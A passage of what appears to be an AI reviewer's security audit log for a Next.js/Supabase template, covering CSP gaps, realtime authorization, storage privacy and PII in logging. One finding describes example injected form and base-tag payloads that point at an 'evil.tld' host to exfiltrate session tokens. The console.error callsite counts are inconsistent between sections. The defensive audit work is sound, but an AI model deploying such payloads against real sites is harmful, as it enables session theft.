|----|----------|--------|-----------|-------------|--------|----------|
| frontend:next-config:csp-missing-form-action-and-base-uri | P2 should-fix | Headers / CSP | `apps/web/next.config.ts:58-68` | The CSP emits 9 directives but is missing two defense-in-depth directives prescribed by the project standard `security-headers.md` (CSP block, lines 36-48): `form-action 'self'` and `base-uri 'self'`. Without `form-action`, an attacker who lands ANY HTML injection (even one that DOMPurify temporarily fails to catch on a future tag flip) can post a `<form action="https://evil.tld/exfil">` that exfiltrates cookies/session tokens via form-based CSRF/exfil; browser does NOT block it because the directive defines the only allowed form-submission targets. Without `base-uri`, an XSS payload injecting `<base href="https://evil.tld/">` reroutes EVERY relative URL on the page (script imports, fetch, image loads, link clicks) to attacker-controlled origin; textbook CSP bypass for any future hydration-script flaw. Both directives are zero-cost (no app affected since all forms post to same-origin and the template never sets a `<base>` tag). Fix: append `"form-action 'self'"` and `"base-uri 'self'"` to the CSP array on line 58-68. Template is forkable: every fork inherits this gap until fixed at source. | Open | -- |
| frontend:next-config:permissions-policy-incomplete | P2 should-fix | Headers | `apps/web/next.config.ts:11-13` | Permissions-Policy disables `camera`, `microphone`, `geolocation`, `browsing-topics` but OMITS `payment`, `usb`, `interest-cohort`, `accelerometer`, `gyroscope`, `magnetometer`, `fullscreen`. The standard `security-headers.md` (line 13) explicitly prescribes `camera=(), microphone=(), geolocation=(), payment=(self)` as the baseline; the template diverges. `interest-cohort=()` (FLoC/Topics opt-out) and the three sensor APIs are commonly recommended deny-list entries that block fingerprinting libs. Fix: replace with `"camera=(), microphone=(), geolocation=(), payment=(self), usb=(), interest-cohort=(), accelerometer=(), gyroscope=(), magnetometer=(), fullscreen=(self), browsing-topics=()"`. | Open | -- |
| frontend:next-config:xfo-csp-frame-ancestors-mismatch | P3 hardening | Headers | `apps/web/next.config.ts:7` vs `apps/web/next.config.ts:67` | The two anti-clickjacking headers disagree: X-Frame-Options says "same-origin frames allowed", CSP `frame-ancestors 'none'` says "no frames at all, ever". Modern browsers prefer CSP, so effective policy is "no frames"; correct for the current template. But the mismatch is a fork-trap: a fork enabling iframe-based widgets will edit X-Frame-Options to `ALLOWALL`, see iframes still blocked, and not realize CSP `frame-ancestors` is the real gate. Recommend tightening X-Frame-Options to `DENY` to match CSP (cleaner contract); document in code comment that forks adding iframes must touch both headers. | Open | -- |
| frontend:marketing-legal:json-ld-injection-future-risk | P3 hardening | XSS (latent) | `apps/web/app/(marketing)/legal/terms/page.tsx:30` + `apps/web/app/(marketing)/legal/privacy/page.tsx:30` | Both legal pages inject JSON-LD via a script tag fed by `JSON.stringify(jsonLd)` through raw HTML injection. Today the `jsonLd` object is 100% static (literals + `env.NEXT_PUBLIC_SITE_URL` which is Zod-validated as a URL). NOT exploitable today. But the pattern is a fork-trap: `JSON.stringify` does NOT escape the literal substring `</script>` (browsers' HTML parser interprets it as script-end regardless of JSON quoting). A fork that adds a dynamic field (e.g., `name: page?.title` reading from `legal_pages` table) immediately ships a stored-XSS sink. Two defenses: (a) escape `</` and U+2028/U+2029 in JSON output via a tiny `jsonLdSafe()` helper, or (b) prefer Next.js's built-in `<Script type="application/ld+json">` from `next/script` (handles escaping). Ship the helper now so the first fork to add a dynamic field is already safe. | Open | -- |
| frontend:next-config:script-src-no-strict-dynamic-no-nonce | P3 hardening | Headers / CSP | `apps/web/next.config.ts:29-33` | `script-src` uses `'self' 'unsafe-inline'` without `'strict-dynamic'` or a per-request nonce. `'unsafe-inline'` is documented in the TODO comment (line 21-22) and promises "Upgrade to nonce-based CSP when Next.js supports it natively." Next.js 13+ supports nonces via middleware/headers. Today the template's `'unsafe-inline'` makes the entire `script-src` directive ineffective against XSS: an injection point writing a script tag would execute. The only XSS gate today is React's auto-escaping + DOMPurify (legal-page-only). Fix: implement nonce-based CSP via Next.js middleware OR cite the issue tracker and defer with a tracked debt item (ADR or app-snapshot DEBT row). Not a P2 because mitigation requires non-trivial middleware change. | Open | -- |
| frontend:next-config:dev-supabase-url-pushed-via-startswith-only | P3 hardening | Headers / CSP | `apps/web/next.config.ts:38-42` | The dev-CSP-allowlist branch fires whenever `NEXT_PUBLIC_SUPABASE_URL` does NOT include `.supabase.co`. The intent is to allow local Supabase (`http://127.0.0.1:54321`). The condition does not guard against a fork misconfiguring `NEXT_PUBLIC_SUPABASE_URL` in production to something like `https://supabase.staging.example.com` (legitimate self-hosted Supabase); the URL flows directly into `connect-src` and `img-src` with no further validation. The Zod schema (`apps/web/lib/env.ts:13`) only enforces `z.url()`. A fork that ships a misconfigured staging URL to production opens `connect-src` to that origin. Mitigation: add a non-blocking warning in `next.config.ts` if the URL is neither `.supabase.co` nor a localhost loopback in production env. | Open | -- |
| frontend:auth-pages:metadata-robots-missing-noindex | Nit | SEO / Privacy | all files in `apps/web/app/(auth)/` (login, sign-up, sign-up-success, forgot-password, update-password, error, logout) + `apps/web/app/robots.ts:7-9` | Auth pages have no `robots: { index: false, follow: false }` in their Metadata exports, and `apps/web/app/robots.ts:7-9` returns `allow: "/"` globally. Search engines will index `/login`, `/sign-up`, `/sign-up-success`, etc. Costs: email enumeration via `site:example.com inurl:sign-up-success` exposing URL structure, SEO dilution (auth pages outrank home page for brand queries). Fix: add `robots: { index: false, follow: false }` to each auth page's Metadata AND/OR change `robots.ts` to `disallow: ["/login", "/sign-up", "/sign-up-success", "/forgot-password", "/update-password", "/error", "/account", "/portal", "/admin"]`. | Open | -- |

### Re-audit of iter-7/8/9-prior baseline (Frontend scope only)

All prior frontend-adjacent items remain RESOLVED:

| Prior item | Verification | Status |
|---|---|---|
| `validateRedirectUrl` defends against open-redirect | Re-confirmed in `(auth)/callback/route.ts:10` and `(auth)/confirm/route.ts:21`; protocol, host, backslash, CRLF all gated | Resolved |
| `handleAuthError` allowlist (USER_FACING_MESSAGES) | `AuthFormError` only displays errors mapped through this allowlist; raw error text cannot reach UI | Resolved |
| DOMPurify on legal_page content_html (XSS) | `apps/web/lib/sanitize-html.ts` + `HtmlRenderer` + server-side `sanitizeLegalPageHtml` in `upsert-legal-page.ts:76` form a two-layer defense | Resolved |
| Tiptap link protocol blocklist | `apps/web/components/ui/minimal-tiptap/utils.ts:64-68` blocks `javascript:`, `file:`, `vbscript:`, `data:` (unless allowBase64) | Resolved |
| Mailto in login form not user-controlled | `supportEmail` resolves from server-side `getPublicAppSettings()` (admin-controlled app_settings); not user-supplied | Resolved |
| chart.tsx raw-HTML injection (shadcn primitive) | Writes CSS variables from typed `ChartConfig`; no user input; pre-built shadcn code | Resolved |
| Console.log leaks in production | No `console.log` in production paths; 4 `console.warn/error` are dev-gated or structured-log fallbacks | Resolved |
| autoComplete on password fields | All password inputs use semantic `current-password`/`new-password`; email fields use `"email"` | Resolved |

### Checklist results (key, Frontend scope)

| Check | Status |
|---|---|
| Raw-HTML injection without sanitization (XSS) | PASS (4 usages, all safe: HtmlRenderer + DOMPurify, chart.tsx CSS-only, legal page JSON-LD static; future-risk flagged as P3) |
| `href` containing user-controlled values without validation | PASS (all dynamic `href` either filter via `isInternalHref` or come from typed config props; auth callback uses `validateRedirectUrl`) |
| `javascript:` protocol | PASS (Tiptap link util blocks; no other dynamic href surface) |
| CSP missing or `unsafe-eval` in prod | PASS (CSP present, `unsafe-eval` gated to NODE_ENV=development) |
| JSON-LD with unescaped user input | PASS today, FAIL latent (see P3 finding) |
| HSTS missing or short | PASS (2-year + preload) |
| X-Frame-Options missing | PASS (SAMEORIGIN; minor mismatch with CSP frame-ancestors flagged P3) |
| X-Content-Type-Options nosniff | PASS |
| Referrer-Policy missing or full-URL | PASS (strict-origin-when-cross-origin) |
| Permissions-Policy missing | PARTIAL (4/11 features deny-listed; see P2 finding) |
| User-controlled values in `href` without protocol validation | PASS (no surface today) |
| Forms without CSRF protection | PASS (Server Actions auto-CSRF same-origin; Route Handlers gated by `withAction` or origin/referer checks) |
| Error messages displaying raw API errors | PASS (`AuthFormError` displays only `handleAuthError`-mapped messages from USER_FACING_MESSAGES allowlist) |
| User input echoed back in error messages | PASS (error code looked up via key into ERROR_MESSAGES allowlist in `/error` page) |
| CSP `unsafe-inline` for styles | PASS for current arch (Tailwind v4 requires it; documented in code comment) |
| Third-party scripts without SRI | PASS (no external script src tags; PostHog loaded via npm bundle) |
| Console.log with sensitive data | PASS (no production console statements with PII or tokens) |
| Missing `<meta name="robots">` on auth pages | FAIL (see Nit finding) |
| OpenGraph exposing internal path structure | PASS (only `/` is OG-tagged on homepage) |
| Form `autocomplete="off"` on password fields | PASS (password fields use semantic autoComplete values per RFC: current-password / new-password) |
| Template fork-safety: CSP allowlist entries production-ready | PASS (localhost branch gated; no hardcoded prod domains) |
| Security headers applied globally | PASS (`headers()` matches `"/(.*)"`, all routes) |
| Hardcoded domain in any header | PASS (only `*.supabase.co` which is the fork-portable Supabase platform domain) |

### Positive observations (Frontend)

- The `sanitize-html.ts` design is exemplary: two distinct configs (default DOMPurify for render-time, narrow ALLOWED_TAGS allowlist for storage), DOCUMENTED rationale in JSDoc, server-side sanitization in `upsert-legal-page.ts` BEFORE the DB write (two-layer defense).
- `HtmlRenderer` is the ONLY user-content-driven raw-HTML injection in the entire app (the other two are shadcn chart CSS-only + static JSON-LD). Narrow attack surface.
- `validateRedirectUrl` on every redirect target in auth callbacks (`/callback`, `/confirm`) plus the login form's pre-auth redirect param consumption. Open-redirect surface = zero.
- All form errors render through `AuthFormError` -> `handleAuthError` -> `USER_FACING_MESSAGES` allowlist (defense-in-depth at three layers).
- `isInternalHref` is conservative: rejects `//` (protocol-relative URLs) which would otherwise let an attacker register an arbitrary external host. Filtering at the boundary between `Link` and `<a>` keeps the `next/link` security model intact.
- CSP `'unsafe-eval'` is correctly gated by `NODE_ENV === "development"`; production never ships eval-permissive CSP.
- The `Cross-Origin-Opener-Policy: same-origin` header is a Spectre/cross-origin-window-isolation hardening that most templates skip. Bonus item.
- `X-XSS-Protection: 0` is the correct modern value (explicit `0` blocks browsers from using the legacy auditor).
- `frame-ancestors 'none'` in CSP defeats clickjacking even on browsers that ignore X-Frame-Options.
- `metadataBase` set from `NEXT_PUBLIC_SITE_URL` ensures OpenGraph and canonical URLs are stable across forks.
- Geist font self-hosted via `next/font` (no external font CDN, no `font-src` extension needed).
- No runtime `eval` or `Function(...)` constructors in the app code.
- Skip-to-content anchor (`apps/web/app/layout.tsx:45-50`) ships by default. A11y bonus.

### Standard improvement opportunity

[standard-radar: nice-to-have] `agent-os/standards/global/security-headers.md` does not include `form-action` or `base-uri` in its CSP block (lines 36-48), which is what allowed the gap in `next.config.ts:58-68` to slip through earlier reviews. Recommend adding both to the standard's CSP template:

```
form-action 'self';
base-uri 'self';
```

Also missing from the standard: a recommendation for `interest-cohort=()` in Permissions-Policy (FLoC/Topics opt-out is widely advised since 2021). Wait for human authorization before editing the standard.

### Verdict

**Approve with Suggestions.** Frontend posture is strong: 0 P0, 0 P1. The two P2 items (CSP missing `form-action` + `base-uri`; Permissions-Policy incomplete vs the standard) are zero-cost fixes that should land before the next squash-to-main because they propagate to every fork. The 4 P3 + 1 Nit are template-quality polish.

Recommended ordering for the fix wave:

1. **First** (5 minutes, mechanical): add `form-action 'self'`, `base-uri 'self'` to CSP; align Permissions-Policy to standard; add robots `disallow` for auth/portal/admin paths in `apps/web/app/robots.ts`. Lands all P2 + 1 Nit.
2. **Then** (10 minutes, single util + 2 call sites): write a `jsonLdSafe()` helper and use it on the 2 legal pages. Lands the P3 future-risk for JSON-LD.
3. **Decide** (ADR-level): X-Frame-Options DENY vs CSP `frame-ancestors 'self'` (pick one), and the nonce-based CSP debt timeline (ADR or DEBT-### row). Both are P3.

No findings re-flag closed iter-7/8/9-prior items. No new rules or standards are needed; gaps are fork-readiness completeness against the existing `security-headers.md` standard.


---

## Iter-9 results: Domain 8 Realtime, Storage, Observability (2026-05-22)

Scoped audit on `dev` (clean tree, post-iter-8 squash). Reviewer: security-reviewer (opus). Read-only. Branch: dev (5f0d339f).

Scope (12 surfaces):

- `packages/hooks/src/use-realtime-channel.ts` (canonical broadcast hook)
- `packages/hooks/src/use-realtime-profile.ts` (user-scoped inline hook)
- `packages/hooks/src/use-notifications.ts` (postgres_changes hook)
- `apps/web/components/realtime/app-settings-listener.tsx` (root layout watcher)
- `apps/web/app/legal/legal-realtime-watcher.tsx` (legal pages watcher)
- 5 broadcast triggers in `supabase/migrations/20260519195650_squashed_baseline.sql:266-394`
- `packages/storage/src/{avatar,avatar.native,file}.ts` + `_internal/*`
- `apps/web/lib/storage/{avatars,constants}.ts` (shims)
- `supabase/functions/storage-{create-upload-url,confirm-file,delete-file}/index.ts`
- `supabase/functions/_shared/storage-constants.ts`
- `apps/web/lib/observability/{index,scrub,environment,posthog-server,flags,flags-server}.ts`
- `apps/web/lib/logging/index.ts`

Final tally: **P0=0, P1=1 new, P2=2 new, P3=2 new, Nit=1 new**. The P1 is a functional bug AND a security-adjacent issue: a client-side realtime subscription is missing `{ config: { private: true } }`, which means once Domain 2's P0 #2 lands (re-applies the `realtime.messages` SELECT policies), this listener will STILL silently fail to receive events. Worse, it is mounted on PUBLIC legal pages where anonymous users have no auth context. Cross-references Domain 2's P0 #2 and Domain 7's broadcast trigger comments.

### Cross-reference to Domain 2 P0 #2 (NOT re-flagged)

Domain 2 (DB/RLS) flagged `realtime:messages:select_policies_lost_in_squash` as P0 in the post-squash baseline. The SELECT policies on `realtime.messages` that gate the 5 admin/profile broadcast topics were lost. Per the request scope, this domain does NOT re-flag it. Below is the topic inventory needed for the Domain 2 fix to be written correctly.

**Required `realtime.messages` SELECT policy reconstruction (for Domain 2 to fix):**

| Topic | Send call site | Required predicate (broadcast hardening standard) |
|---|---|---|
| `admin-users-updates` | `broadcast_admin_users_change()` (migration line 271) | `realtime.topic() = 'admin-users-updates' AND public.is_admin()` |
| `app-settings-updates` | `broadcast_app_settings_change()` (line 297) | `realtime.topic() = 'app-settings-updates' AND public.is_admin()` |
| `admin-audit-logs-updates` | `broadcast_audit_log_insert()` (line 324) | `realtime.topic() = 'admin-audit-logs-updates' AND public.is_admin()` |
| `legal-pages-updates` | `broadcast_legal_pages_change()` (line 351) | `realtime.topic() = 'legal-pages-updates' AND public.is_admin()` -- BUT see P1 below: the client listener is on a PUBLIC route, which means either the policy must allow `anon` (insecure) or the listener is on the wrong layer |
| `user:{uid}:profile` | `broadcast_profile_change()` (line 380) | `realtime.topic() = 'user:' || (auth.jwt() ->> 'sub') || ':profile'` -- topic owner only |

Iter-8 history (line 79 of this file) records the two policies that previously existed: "Admin realtime topics" (covered the 4 admin-scoped topics) and "Profile topic owner only" (covered the profile topic). Domain 2's fix should re-emit both.

### Findings

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| realtime:legal-watcher:missing_private_true | P1 (functional bug + post-fix gap) | Realtime / Cross-domain | `apps/web/app/legal/legal-realtime-watcher.tsx:18-22` AND `apps/web/app/(marketing)/legal/layout.tsx:7` | `LegalRealtimeWatcher` subscribes to `legal-pages-updates` WITHOUT `{ config: { private: true } }`. The corresponding broadcast trigger sends with `private=true` (migration line 358). Per `~/.claude/agent-os/standards/supabase/realtime-broadcast-hardening.md` two-layer authorization: the SEND uses private=true AND the client must opt-in with private=true AND there must be a SELECT policy on realtime.messages. Today this listener never receives events (the missing client-side opt-in blocks at the channel gate before policy evaluation). After Domain 2's P0 #2 fix lands and re-emits the SELECT policy, this listener will STILL silently fail (the client never asked for the private channel). A second, deeper problem: this watcher is mounted in `/app/(marketing)/legal/layout.tsx` (PUBLIC marketing route) AND in `/app/legal/layout.tsx`. The intended SELECT policy from iter-7/8 baseline was "admin-scoped". A public anonymous visitor cannot be an admin, so even with private=true opt-in they still cannot receive these events. Either (a) the trigger comment is correct ("admin settings tab only; public legal pages SSR-render the row, no realtime"): in which case the mount in `(marketing)/legal/layout.tsx` is DEAD CODE and should be deleted, OR (b) the public legal pages should re-render live: in which case the trigger needs to switch to `private=false` (public broadcast) AND the topic name needs to remain admin-policy-free OR a separate `legal-pages-public-updates` topic must be added with no auth gate. Recommendation (b) is the right product call (public legal pages need to reflect admin edits live; that is the whole point of having a watcher there), but it requires a deliberate decision because flipping a topic from `private=true` to `private=false` is a security boundary change. Fix scope: pair this with the Domain 2 P0 #2 fix so the listener, the trigger, and the SELECT policy land in the same migration / commit. Do NOT add `{ config: { private: true } }` blindly without also resolving the policy-scope question. | Open | -- |
| storage:avatars:public_bucket_pii_leak_class | P2 | Storage / Privacy | `supabase/config.toml:124-130` + `supabase/migrations/20260519195650_squashed_baseline.sql:4848-4860` + `packages/storage/src/avatar.ts:91` | The `avatars` bucket is configured `public = true` and the SELECT policy on `storage.objects` is `"Authenticated users can view avatars"` allowing ANY authenticated user to view ANY avatar by guessing the path. The path scheme is `{userId}/avatar.webp` -- predictable IF you know a user's UUID. In iter-7 follow-up this was documented as intentional with the rationale "avatars are intentionally shareable; matches most SaaS conventions" (ADR-0087 / iter-7 storage:avatars:public_bucket_intentional, line 62 of this file). The intent is sound for the template default, BUT three privacy considerations are NOT documented anywhere a fork can find them: (1) the public bucket means avatars cached at the Supabase CDN survive after a user is deactivated or deleted (DELETE policy on avatars exists but CDN cache persists ~1h), so a deactivated user's photo remains addressable until cache expiry; (2) the avatar URL is built via `getPublicUrl()` which embeds the bucket path including the user UUID, leaking the target user's UUID to anyone who sees the URL (e.g., copied into a Slack message, a logged URL); (3) GIF is allowed in config.toml allowed_mime_types but `compressImage()` forces output to `image/webp`, so a GIF uploaded via the avatar path gets transcoded but the original GIF bytes are sent to the server before the client compresses (acceptable for the template but worth flagging). The hardening path: keep `public = true` for fork ergonomics, but add a one-paragraph note to `agent-os/standards/supabase/storage-and-images.md` "When avatars become non-shareable" listing the three triggers (regulated industries, internal-only platforms, kid-targeted apps with COPPA exposure) that should flip the bucket to `public = false` + add signed-URL pattern. The privacy class is "soft information disclosure" similar to the `app_role` visibility flagged by Domain 2 (line 228 of this file). | Open | -- |
| privacy:hooks:console_error_postgrest_leak | P2 | Privacy / Observability | `packages/hooks/src/use-admin-users.ts:153` + `use-admin-audit-logs.ts:155` + `use-app-settings.ts:45,67` + `use-profile.ts:55,167` (6 callsites in shared hooks) | Six React Query `meta.errorHandler` and mutation `onError` callbacks dump raw error objects to `console.error`. Today this is harmless (PostHog browser SDK does NOT automatically ingest `console.error`; only explicit `captureException` does). BUT the template comments at `use-profile.ts:95-96` explicitly anticipate "Future session-replay tools (LogRocket, FullStory, Sentry Replay) ingest console.error" -- and that mitigation was applied ONLY to one callsite (`use-profile.ts:96` logs only `Object.keys(data)`). The other 5 sites still pass the FULL error object, which on Postgrest errors includes `error.details` and `error.hint` (SQL text + column references). When a fork wires session replay tools (a common Pareto trajectory for analytics-first products), these 5 callsites become PII / schema leakage vectors. Fix: replace the 5 raw `console.error(err)` patterns with either (a) the established `reportError(err)` from `@/lib/observability` (which scrubs JWT/email/UUID per scrub.ts), or (b) shape-only logging like `console.error(msg, { code: err.code, name: err.name })`. The fix is mechanical (six 2-line edits) but it removes a future-leak class entirely. | Open | -- |
| realtime:silent-fail:dev_warning_dev_only | P3 | DX / Realtime hardening | `packages/hooks/src/use-realtime-channel.ts:57-89` | The dev-only "no events in 30s" warning is the right idea (silent realtime failure is the #1 debugging pain in two-layer ACL setups), but it fires ONLY when `process.env.NODE_ENV !== "production"`. Forks deploying to Vercel preview environments hit this with `NODE_ENV=production` too (Vercel sets it in preview). A preview env where realtime is broken in the first hour after deploy will silently swallow the warning. Two options: (a) gate by `process.env.VERCEL_ENV !== "production"` (covers preview), or (b) gate by `isObservabilityEnabled()` + emit via `reportError("realtime_silence_30s", { channel, event })` so the warning lands in PostHog where it can alert on. Option (b) is also a future-proofing path: once a fork wires PostHog, "realtime silently broken in production" becomes a queryable signal instead of an invisible UX defect. Same pattern would benefit `use-realtime-profile.ts` and `useRealtimeNotifications` (no equivalent warning at all). | Open | -- |
| storage:public_url:user_id_in_url | P3 | Privacy / URL composition | `packages/db/src/storage.ts:33` + `packages/storage/src/avatar.ts:92` | `getPublicUrl(path)` produces `https://{ref}.supabase.co/storage/v1/object/public/avatars/{userId}/avatar.webp`. The user UUID appears in the URL string. The avatar `<img src="...">` lands in browser history, server logs (if any), Referer headers when the avatar is rendered inside an email or external embed, and crash reports. Combined with `app_role` visibility (Domain 2 P3), an attacker who can read profile rows can correlate UUID -> user identity -> role. The fix here is NOT to change the URL (that would break the design rationale for the public bucket), but to add a comment / standard note documenting the trade-off: "the avatar URL leaks the target user's UUID; for forks where UUIDs are sensitive (e.g., internal platforms where UUID = employee ID), switch to signed URLs via avatar.signed.ts adapter". Sibling to the P2 above. | Open | -- |
| observability:scrub:email_local_part_kept | Nit | Observability / Privacy | `apps/web/lib/observability/scrub.ts:14-23` | `EMAIL_RE = /[\w.+\-]+@[\w-]+\.[\w.-]+/g` and `UUID_RE` work as designed against bare emails and bare UUIDs in strings. They will NOT catch: (a) email split across two adjacent fields (`firstName: "alice", lastName: "smith@example.com"` -- the lastName matches the regex, fine), (b) the local-part-only form ("contact alice for details" -- intentional, alice is not an email), (c) base64-encoded JSON or JWTs wrapped in containers (`Bearer eyJ...` matches; ` { "token": "eyJ..." }` matches via JWT regex). The current regex set is solid for the canonical PII shapes. Possible enhancements (NOT must-fix for the template): (1) add a phone-number regex (E.164 `+\d{8,15}`) since the Pareto target audience includes verticals that collect phones; (2) add an IPv4/IPv6 regex if `request.ip` ever lands in a logged context (legal exposure under GDPR depending on retention); (3) expose the regex set as a constant so a fork can extend it. Document the gap inline. | Open | -- |

### Realtime channels inventory

| Topic name | Send privacy | Subscriber file | Subscriber opts in private? | Cleanup | TOKEN_REFRESHED handled? | SIGNED_OUT handled? | Mount scope |
|---|---|---|---|---|---|---|---|
| `admin-users-updates` | `private=true` (migration line 271) | `packages/hooks/src/use-admin-users.ts:102` via `useRealtimeChannel` | YES (`use-realtime-channel.ts:70`) | YES (line 115) | YES (line 99) | YES (line 102) | admin tab only |
| `app-settings-updates` | `private=true` (migration line 297) | `packages/hooks/src/use-app-settings.ts:30` + `use-notification-flags.ts:43` + `apps/web/components/realtime/app-settings-listener.tsx:37` (root) | YES (all three) | YES (all) | YES (all) | YES (all) | admin tab + root layout (universal) |
| `admin-audit-logs-updates` | `private=true` (migration line 324) | `packages/hooks/src/use-admin-audit-logs.ts:104` via `useRealtimeChannel` | YES | YES | YES | YES | admin tab only |
| `legal-pages-updates` | `private=true` (migration line 351) | `apps/web/app/legal/legal-realtime-watcher.tsx:19` (PUBLIC + admin) AND `packages/hooks/src/use-legal-pages.ts:88` (admin only) | **NO** for the watcher (FINDING P1 above); YES for the admin hook | YES | NO for the watcher (component does not handle auth events); YES for the admin hook | NO for the watcher; YES for admin hook | **PUBLIC layout** + admin tab |
| `user:{uid}:profile` | `private=true` (migration line 380, with stripped payload) | `packages/hooks/src/use-realtime-profile.ts:50` (inline, not generic) | YES | YES (line 95) | YES (line 73) | YES (line 79) | per-user (any authenticated page) |
| `user-notifications:{uid}` | `postgres_changes` (RLS-gated, no broadcast) | `packages/hooks/src/use-notifications.ts:122` | N/A (postgres_changes, not broadcast) | YES (ref-counted, line 167) | YES (line 156) | YES (line 158) | per-user (any authenticated page) |

**Observations:**

- All 5 BROADCAST topics correctly send with `private=true` -- no `private: false` in the codebase (verified with grep).
- 1 of 6 subscribers fails the two-layer opt-in (`legal-realtime-watcher.tsx` -- finding P1 above).
- TOKEN_REFRESHED is handled in 5 of 6 subscribers. The miss is `legal-realtime-watcher.tsx` (no auth listener at all) -- standalone gap because the watcher today never works post-rotation. After P1 fix, TOKEN_REFRESHED handling should be added.
- SIGNED_OUT is handled in 5 of 6 subscribers -- same miss.
- `useRealtimeNotifications` correctly uses postgres_changes (RLS on `public.notifications` is the auth layer, NOT realtime.messages), so no broadcast hardening applies. The hook also correctly does NOT pass `private: true` (postgres_changes doesn't read it; setting it would be misleading). Comment at line 105-106 documents this intentional difference -- good DX.
- `useRealtimeChannel` (canonical) ships a dev-only "no events in 30s" silent-failure detector. Good defensive design; P3 above proposes extending it to preview environments.

### Storage buckets inventory

| Bucket | public? | size limit | MIME allowlist | SELECT policy | INSERT policy | UPDATE policy | DELETE policy | Path scheme | Use case |
|---|---|---|---|---|---|---|---|---|---|
| `app-assets` | not seeded in migration / config (bucket NOT explicitly created in baseline; admin policies reference it as `'app-assets'::text`) | inherits `[storage] file_size_limit = "50MiB"` | none configured | "Anyone can view app assets" (public SELECT, no role limit) | admins only via `app_role='admin'` profile check | admins only | admins only | TBD (no upload path shipped yet) | brand logos, marketing |
| `avatars` | **PUBLIC** (config.toml:128 -- intentional, ADR-0087) | 5 MiB | image/jpeg, png, webp, gif | "Authenticated users can view avatars" (any authed user, any folder) | "User can upload own avatar" (folder[1] = auth.uid()) | "User can update own avatar" (folder[1] = auth.uid()) | "User can delete own avatar" (folder[1] = auth.uid()) | `{userId}/avatar.webp` (stable; upsert) | profile photos |
| `files` | private | 50 MiB | pdf, jpeg, png, webp, docx, xlsx | `files_select` (folder[1] = auth.uid(), TO authenticated) | `files_insert` (folder[1] = auth.uid()) | `files_update` (folder[1] = auth.uid()) | `files_delete` (folder[1] = auth.uid()) | `{userId}/{entityType}/{uuid}.{ext}` | user documents, attachments |
| `temp` | private | 50 MiB | same as files | `temp_select` (folder[1] = auth.uid()) | `temp_insert` | `temp_update` | `temp_delete` | `{userId}/{entityType}/{uuid}.{ext}` | staging uploads before confirm |

**Observations:**

- `app-assets` bucket is referenced in 4 RLS policies (line 4824-4844) but is NOT created in `supabase/config.toml` (only `files`, `temp`, `avatars` are seeded). Forks running `supabase db reset` start with the policies but no bucket: the bucket must be created manually via dashboard OR via a future fork-time migration. This is a known DX gap, not a security issue (the policies fail closed without a bucket).
- All 4 user-data buckets enforce path-based ownership: `(storage.foldername(name))[1] = auth.uid()::text`. This is the correct pattern.
- INSERT/UPDATE parity: every bucket's UPDATE policy mirrors the INSERT predicate. No privilege-escalation gap.
- Avatars bucket SELECT policy default-roles to PUBLIC (verified via the `TO` clause absence on line 4848). Iter-8 follow-up commit `5f3fc42` hardened these to `TO authenticated`; the squashed baseline regressed to the original. This is part of the same squash-regression class as Domain 2 P0 #1 (function grants) and tracked under that fix.
- `temp` bucket has no automatic cleanup cron documented. Files uploaded but never confirmed (signed URL minted but `confirm_user_file` never called) accumulate. Janitor mention exists in EF comments but is not implemented. Operational, not security; flag for a future ops review.

### Edge Function storage handlers (auth + validation summary)

Re-verified against iter-9 Domain 3 audit (which covered EFs comprehensively). All three storage EFs:

| Property | storage-create-upload-url | storage-confirm-file | storage-delete-file |
|---|---|---|---|
| Auth | Bearer JWT via `createAuthClient` + `getUser()` | same | same |
| Rate limit | 20/min per user, op-scoped key `storage:create:{userId}` | 20/min, `storage:confirm:{userId}` | 20/min, `storage:delete:{userId}` |
| Input validation | bucket allowlist + entity-type allowlist + MIME allowlist + size cap | UUID regex + entity-type allowlist + UUID regex | UUID regex |
| Path traversal defense | sanitizeFileName + UUID-suffixed path | N/A (works on existing fileId) | N/A |
| Enumeration defense | N/A (no public ID exposure) | invalid UUID -> 404 (matches "not found" for valid-but-unowned) | invalid UUID -> 404 (matches not-found) |
| Order-of-ops | DB row FIRST then signed URL (orphan-row recoverable) | RPC idempotent + audit AFTER (correct) | DB soft-delete FIRST then storage remove (orphan-storage recoverable) |
| MIME magic-byte validation | client-side only (`validate-image.ts`) -- EF trusts client-declared MIME for non-image paths | N/A (post-upload) | N/A |

**MIME validation gap (P3, documented as known):** the EF `storage-create-upload-url` validates the client-DECLARED MIME against an allowlist but does NOT inspect the file bytes. The signed-URL upload step that follows is direct browser-to-Storage. A malicious client can declare `image/png` and upload a PDF; storage-server-side MIME is not enforced. Defense: server-side magic-byte validation must happen on Storage itself OR a post-upload EF must validate. Today, since `files` bucket is private and only the owner can read their own files, the blast radius is limited to "user uploads junk into their own folder". Not P0/P1 today, but a fork that adds file sharing across users would need this hardened. Flagged here for awareness; not a separate finding because it is well-understood and the trade-off is acceptable for the template default.

### Observability PII audit

| Function | Callers (production code) | PII risk | Mitigation |
|---|---|---|---|
| `reportError(error, context)` | 21 callsites across `apps/web/components/**`, `apps/web/lib/hooks/**`, `apps/web/lib/logging/index.ts`, `apps/web/lib/email/index.ts` | error message + context object | `scrubContext()` redacts emails, JWTs, UUIDs in strings before crossing SDK boundary (`scrub.ts:14-23`) |
| `trackEvent(name, properties)` | **ZERO callsites** in production code; only tests reference it | N/A (no production usage yet) | Same scrubbing applies when wired |
| `identifyUser(userId, traits)` | **ZERO callsites** in production code; only tests | N/A | Same |
| `resetUser()` | ZERO production callsites; only tests | N/A | N/A |
| `logError/logAudit/logAnalytics/logIntegration` (server DB logging) | Internal `lib/logging/index.ts` only -- callers wrap with these helpers | Errors caught inside RPC try/catch fall back to `reportError` (scrubbed) | Two-layer: DB log is canonical, PostHog is best-effort fallback |
| Browser console.* | 9 callsites in shared hooks (`packages/hooks/src/*`) emit raw errors | session-replay tools (LogRocket, FullStory, Sentry Replay) ingest console.error; PII risk WHEN forks wire those tools | 1 of 9 hardened in iter-8 (`use-profile.ts:96` logs only keys); 8 remain raw (P2 finding above) |

**Net assessment:** the canonical observability API (`reportError`, `trackEvent`, `identifyUser`) is PII-safe by construction (scrubContext on every payload). The leak vector is `console.error` in shared hooks bypassing the canonical API. Today this is harmless because no session-replay tool is wired. The P2 finding above closes it BEFORE a fork wires LogRocket/FullStory/Sentry Replay and silently starts leaking.

**Positive: zero `trackEvent` callers**. The Pareto template does NOT yet emit any product analytics. This is a clean slate -- when the first event is added, the scrubbing pipeline catches it. The PostHog server SDK is `flushAt: 1, flushInterval: 0` (`posthog-server.ts:15`), which means no buffered PII risk on server restart.

### Logging strategy verification

